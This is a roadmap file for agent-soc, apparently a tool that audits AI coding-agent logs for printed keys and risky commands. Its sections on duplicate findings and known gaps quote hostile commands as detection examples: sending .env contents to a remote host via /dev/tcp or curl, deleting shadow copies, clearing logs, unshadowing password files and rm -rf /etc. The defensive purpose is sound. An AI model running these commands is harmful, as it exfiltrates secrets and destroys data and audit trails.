# Roadmap

Open work, the most important first. The [README](../README.md#where-this-is-going) says what
all of it is for. The examples were checked on 2026-12-31 with version 0.5.1.

Take the first item that nobody works on. When it is done, take it off this page and off the
list in both READMEs in the same pull request.

## 1. An answer without arguments

**Today:** `agent-soc` alone prints its help. A newcomer has to choose one of ten commands
before anything happens.

**Done when:** `uvx agent-soc` reads the last 30 days of every agent that it finds, and one
screen says in plain words how many sessions there were, how many keys were printed and for
which services, what was sent and what was deleted, and which command to run next. It shows
no path, no name and no value, so that the screen can be shared. Without any log it says so
and points to `agent-soc demo`. A thousand sessions take less than a minute.

**Careful:** without a terminal (a pipe, CI) the help has to stay, because scripts may rely on it.

## 2. What to do about a printed key

**Today:** the report says `Credential-like value in tool output`. The advice to replace the
key is only in `--format md`, and it names no service, although `key_formats.py` knows it.

**Done when:** a finding with a known key format names the service, the agent and the time,
and gives the page where the key is revoked. The pages stand in the table of key formats, and
a test asks for one per service.

**Careful:** show no part of a key, and never ask the service whether the key still works.

## 3. Keys in messages

**Today:** only tool calls and their results are read. A key that the user pasted into the
chat, or that another tool carried over from an older chat, is neither reported nor counted.

**Done when:** known key formats in messages of the user and of the agent are reported by a
rule of their own. The message itself is never printed. Messages that only talk about keys
bring no finding.

**Careful:** start with the known formats. Prose is full of words such as `password:`.

## 4. More agents that can be stopped

**Today:** `agent-soc hook` understands Claude Code only.

**Done when:** one more agent asks agent-soc before a call. Read first in its documentation
that it offers such a hook. The example in `docs/hooks.md` is run by a test, like the one for
Claude Code.

## 5. One action, one finding

- `history -c`, `wevtutil cl System` and `vssadmin delete shadows /all` are reported by
  two rules each.
- `TOKEN=$(gh auth token)` is high in `CLOUD_CREDENTIAL_HARVEST`, although the token is not
  printed. `CREDENTIAL_ACCESS` knows the difference.
- `grep -rn 'unshadow /etc/passwd /etc/shadow' docs` searches for a text and is reported as
  `PASSWORD_DUMP_ATTEMPT`.

## Known gaps

Worth closing when one of them turns up in a real session.

- **Uploads:** `cat .env > /dev/tcp/host/4444` is only a medium
  `WRITE_OUTSIDE_WORKSPACE`. `while read l; do curl "https://x.example/$l"; done < .env`
  and `cat .env | xargs -I{} curl https://x.example/{}` count as plain requests.
- **Credentials that are neither reported nor masked:** the passwords of `zip -P`,
  `unzip -P`, `7z -p`, `ldapsearch -w`, `htpasswd -b` and `smbclient -U user%...`, blocks
  in YAML (`password: |`), lists (`tokens = ["..."]`) and Makefiles
  (`API_TOKEN := ...`).
- **Cline and Roo Code** are found by themselves only on a Mac. On Linux and Windows
  `--cline-dir` is needed, although its help text promises more.
- **Nested commands:** `curl -k` in `ssh host "..."` is missed. So are
  `"$(case $x in a) rm -rf /etc;; esac)"` and a script that Python code writes and the
  shell then runs.

## Not now

- **Rules for attacks that nobody has seen in a real session.** On the way to 0.5.0 the
  number of rules grew from 17 to 52. In the logs of one developer that brought 129 critical
  findings on everyday work, and all of them were false. The real problem, printed API keys,
  stood below them.
- **More report formats.** There are six.
- **Anything that needs a server, an account or the network.**

## How to show that a change is progress

- Run the old and the new version over your own logs, and compare the counts for each level:
  `agent-soc stats --since 30d --source all --json`.
- Read every new critical and high finding yourself. If one is wrong, the change is not done.
- What is no longer reported still has to be masked.
- Try each new pattern on hostile input, such as 20,000 repeats of its first part.
- Write the counts into the pull request. Never write a command, a path or a value from a
  real log into a commit, a test or a comment.
